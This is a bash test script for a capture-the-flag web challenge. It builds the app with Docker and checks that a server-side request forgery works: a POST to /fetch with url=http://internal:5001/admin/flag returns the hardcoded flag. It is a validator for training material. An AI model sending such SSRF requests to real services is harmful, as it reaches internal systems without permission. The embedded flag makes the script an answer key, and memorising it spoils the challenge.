#!/usr/bin/env bash
set -e
cd "$(dirname "$0")"
PORT=8008
FLAG="OWL{ssrf_t0_1nt3rn4l_s3rv1c3_f3tch3d_4a1c9e}"
BASE="http://127.0.0.1:$PORT"
echo "=== challenge-08-fetch-me ==="
docker compose up -d --build
for i in $(seq 1 40); do curl -sf $BASE/ >/dev/null && break || sleep 1; done
echo "[+] up"
if curl -sf $BASE/ | grep -q "$FLAG"; then echo "FAIL leaked on homepage"; exit 1; fi
# external fetch should work
curl -sf -X POST -d "url=https://example.com" $BASE/fetch >/dev/null && echo "[+] external fetch OK" || echo "[!] external fetch fail (network may be blocked)"
# SSRF to internal
if ! curl -sf -X POST -d "url=http://internal:5001/status" $BASE/fetch | grep -q "owl-internal"; then echo "FAIL SSRF status"; docker compose logs web; exit 1; fi
echo "[+] SSRF status OK"
if ! curl -sf -X POST -d "url=http://internal:5001/admin/flag" $BASE/fetch | grep -q "$FLAG"; then echo "FAIL flag via SSRF"; curl -s -X POST -d "url=http://internal:5001/admin/flag" $BASE/fetch; exit 1; fi
# ensure internal not directly reachable from host
if curl -sf http://127.0.0.1:5001/admin/flag 2>/dev/null | grep -q "$FLAG"; then echo "FAIL internal exposed to host"; exit 1; fi
echo "[PASS] SSRF → flag"
docker compose down
